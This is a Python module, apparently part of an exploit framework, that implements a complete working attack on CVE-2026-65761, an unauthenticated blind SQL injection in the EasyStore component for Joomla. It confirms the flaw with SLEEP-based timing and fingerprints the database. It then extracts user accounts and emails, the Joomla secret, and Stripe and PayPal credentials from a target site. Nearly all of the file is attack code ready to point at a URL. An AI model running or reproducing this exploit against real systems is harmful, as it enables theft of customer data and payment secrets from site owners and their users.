# function/cve_2026_65761.py
"""
CVE-2026-65761 — EasyStore for Joomla Unauthenticated SQL Injection
CVSS 9.3 | Affected: <= 2.0.1 | JoomShaper | Fixed: 2.0.2

Vulnerability:
    filter_sortby direction parameter is concatenated raw into ORDER BY.
    Column is validated against allowedFields, direction is NOT.

Payload:
    filter_sortby=price-ASC,(SELECT SLEEP(5))

    Time-based blind SQLi. No webshell written — this function dumps data
    (users, config) rather than dropping a shell.

Discovery: Phil Taylor (mySites.guru) — 2026-07
Patch:     FilterHelper.php:741 + ProductsModel.php:918 (ASC/DESC allow-list)

Contract: exploit(target, **kwargs) -> dict
"""

import re
import ssl
import time
import socket
import urllib.parse
import urllib.request
from typing import Optional

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-65761"
VULN_NAME = "EasyStore Joomla Unauthenticated SQL Injection"
DEFAULT_TIMEOUT = 20

COLS = ("ordering", "featured", "best_selling", "title", "price", "created")

# URL encoders: the payload must survive `order-direction` parsing
BASELINE_SLEEP = 5
TRUE_SLEEP     = 2

ALLOWED_PRINT = set(range(32, 127))


# ─── low-level ───

def _ssl_opener():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    op = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
    op.addheaders = [("User-Agent", "Mozilla/5.0")]
    return op


def _sqli(base: str, direction: str, timeout: int,
          opener, counter: list) -> tuple:
    """Send one time-based request. Returns (elapsed, body)."""
    counter[0] += 1
    payload = "%s-%s" % (COLS[0], direction)
    params = {
        "option": "com_easystore",
        "view": "products",
        "filter_sortby": payload,
        "format": "html",
    }
    url = "%s/index.php?%s" % (base, urllib.parse.urlencode(params))
    t1 = time.monotonic()
    try:
        r = opener.open(urllib.request.Request(url), timeout=timeout)
        body = r.read().decode("utf-8", "replace")
        return time.monotonic() - t1, body
    except Exception:
        return time.monotonic() - t1, ""


def _detect(base: str, timeout: int, opener, counter: list) -> float:
    """
    Time-based detection. Returns delay_seconds.
    Uses two baseline requests, then SLEEP(5); requires >= 4s above baseline.
    """
    delays = []
    for _ in range(2):
        d, _ = _sqli(base, "ASC,(SELECT 0)", timeout, opener, counter)
        delays.append(d)
    baseline = sum(delays) / len(delays)

    inj, _ = _sqli(base, "ASC,(SELECT SLEEP(%d))" % BASELINE_SLEEP,
                   timeout, opener, counter)
    return inj - baseline


def _true(base: str, condition: str, timeout: int,
          opener, counter: list) -> bool:
    """
    Boolean oracle with double-check:
      TRUE  -> delay > 1.5s (SLEEP(2))
      FALSE -> delay < 1.0s (SLEEP(0))
    A single ambiguous sample triggers a second confirm sample.
    """
    d1, _ = _sqli(base, "ASC,(SELECT IF((%s),SLEEP(%d),0))" % (condition, TRUE_SLEEP),
                  timeout, opener, counter)
    if d1 > 1.5:
        return True
    if d1 < 1.0:
        return False
    # ambiguous — confirm once
    d2, _ = _sqli(base, "ASC,(SELECT IF((%s),SLEEP(%d),0))" % (condition, TRUE_SLEEP),
                  timeout, opener, counter)
    return d2 > 1.5


def _length(base: str, query: str, timeout: int, opener, counter: list,
            max_len: int = 256) -> int:
    # quick bound check to avoid full binary search on short strings
    if not _true(base, "LENGTH((%s))>=64" % query, timeout, opener, counter):
        max_len = min(max_len, 64)
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if _true(base, "LENGTH((%s))>=%d" % (query, mid),
                 timeout, opener, counter):
            lo = mid
        else:
            hi = mid - 1
    return lo


def _char(base: str, query: str, pos: int, timeout: int,
          opener, counter: list) -> str:
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if _true(base, "ASCII(SUBSTRING((%s),%d,1))>%d" % (query, pos, mid),
                 timeout, opener, counter):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo) if lo in ALLOWED_PRINT else "?"


def _extract(base: str, query: str, timeout: int, opener, counter: list,
             max_len: int = 256) -> str:
    length = _length(base, query, timeout, opener, counter, max_len)
    if length == 0:
        return ""
    out = []
    for pos in range(1, length + 1):
        ch = _char(base, query, pos, timeout, opener, counter)
        if not ch:
            break
        out.append(ch)
    return "".join(out).strip()


# ─── steps ───

def _fingerprint(base: str, timeout: int, opener, counter: list) -> dict:
    info = {}
    info["version"] = _extract(base, "SELECT VERSION()", timeout, opener, counter, 64)
    info["database"] = _extract(base, "SELECT DATABASE()", timeout, opener, counter, 64)
    info["user"] = _extract(base, "SELECT USER()", timeout, opener, counter, 64)
    tbl = _extract(
        base,
        "SELECT TABLE_NAME FROM information_schema.TABLES "
        "WHERE TABLE_NAME LIKE '%users' AND TABLE_SCHEMA=DATABASE() LIMIT 1",
        timeout, opener, counter, 64,
    )
    if tbl and tbl.endswith("users"):
        info["prefix"] = tbl.rsplit("users", 1)[0]
    else:
        info["prefix"] = "jos_"
    return info


def _dump_users(base: str, prefix: str, timeout: int, opener, counter: list,
                max_users: int = 5) -> list:
    utbl = "%susers" % prefix
    count_str = _extract(base, "SELECT COUNT(*) FROM %s" % utbl,
                         timeout, opener, counter, 10)
    total = int(count_str) if count_str.isdigit() else 0
    users = []
    for i in range(min(total, max_users)):
        login = _extract(base,
                         "SELECT username FROM %s LIMIT 1 OFFSET %d" % (utbl, i),
                         timeout, opener, counter, 50)
        email = _extract(base,
                         "SELECT email FROM %s LIMIT 1 OFFSET %d" % (utbl, i),
                         timeout, opener, counter, 64)
        name = _extract(base,
                        "SELECT name FROM %s LIMIT 1 OFFSET %d" % (utbl, i),
                        timeout, opener, counter, 64)
        if login or email or name:
            users.append({"username": login, "email": email, "name": name})
    return users


def _dump_config(base: str, prefix: str, timeout: int, opener, counter: list) -> dict:
    """Dump Joomla secret + EasyStore params. NOTE: uses `{prefix}extensions`, not `#__`."""
    cfg = {}
    ext = "%sextensions" % prefix
    secret = _extract(base,
                      "SELECT secret FROM %s WHERE extension_id=1" % ext,
                      timeout, opener, counter, 64)
    if secret:
        cfg["secret"] = secret

    es = _extract(base,
                  "SELECT params FROM %s WHERE element='com_easystore' LIMIT 1" % ext,
                  timeout, opener, counter, 512)
    if es:
        cfg["easystore_params_raw"] = es
        for key in ("paypal_email", "stripe_publishable_key", "stripe_secret_key"):
            m = re.search(r'"%s"\s*:\s*"([^"]+)"' % key, es)
            if m:
                cfg[key] = m.group(1)

    mail = _extract(base,
                    "SELECT params FROM %s WHERE element='com_mailto' LIMIT 1" % ext,
                    timeout, opener, counter, 256)
    if mail:
        cfg["mailto_params_raw"] = mail
    return cfg


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            dump_users=True, dump_config=False, max_users=5, **kwargs):
    """
    Run CVE-2026-65761 against a single target.

    Args:
        target:      base URL (e.g. "https://victim.com")
        debug:       verbose logging
        cleanup:     no-op (SQLi writes nothing)
        timeout:     per-request timeout
        dump_users:  dump Joomla users table (default True)
        dump_config: dump Joomla secret + EasyStore params (default False — slow)
        max_users:   max users to dump (default 5)

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }

    if not target:
        base_result["error"] = "invalid target"
        return base_result

    base = target.strip().rstrip("/")
    if not (base.startswith("http://") or base.startswith("https://")):
        base = "https://" + base

    counter = [0]
    details = {"target": base, "shell_url": None, "uploaded": False,
               "data": [], "fingerprint": {}, "config": {}}
    error = None
    success = False
    fingerprint = {}

    socket.setdefaulttimeout(timeout)
    opener = _ssl_opener()

    try:
        # 1. detect
        delay = _detect(base, timeout, opener, counter)
        if debug:
            print("  [detect] baseline delta: %.2fs" % delay)
        if delay < 4.0:
            error = "not vulnerable (delay %.2fs < 4s)" % delay
            raise RuntimeError(error)

        if debug:
            print("  [detect] sqli confirmed (%.2fs)" % delay)

        # 2. fingerprint
        fingerprint = _fingerprint(base, timeout, opener, counter)
        details["fingerprint"] = fingerprint
        prefix = fingerprint.get("prefix") or "jos_"
        if debug:
            print("  [fp] version=%s db=%s user=%s prefix=%s"
                  % (fingerprint.get("version"),
                     fingerprint.get("database"),
                     fingerprint.get("user"),
                     prefix))

        # 3. optional dumps
        if dump_users:
            users = _dump_users(base, prefix, timeout, opener, counter, max_users)
            details["data"] = users
            if debug:
                for u in users:
                    print("  [user] %s <%s> %s"
                          % (u.get("username"), u.get("email"), u.get("name")))
        if dump_config:
            cfg = _dump_config(base, prefix, timeout, opener, counter)
            details["config"] = cfg
            if debug:
                for k, v in cfg.items():
                    print("  [cfg] %s = %s" % (k, str(v)[:60]))

        success = True
    except RuntimeError as e:
        error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        details["requests"] = counter[0]

    if success:
        n = len(details["data"])
        ver = fingerprint.get("version") or "?"
        if n:
            summary = "sqli confirmed: %d user(s) dumped (mysql v%s)" % (n, ver)
        else:
            summary = "sqli confirmed (mysql v%s)" % ver
    else:
        summary = error or "not vulnerable"

    return {
        "success": success,
        "rce": False,            # SQLi never gives code exec via this vector
        "target": base,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": None,
            "uploaded": False,
            "data": details["data"],
            "fingerprint": details["fingerprint"],
            "config": details["config"],
            "requests": details["requests"],
        },
        "error": error,
    }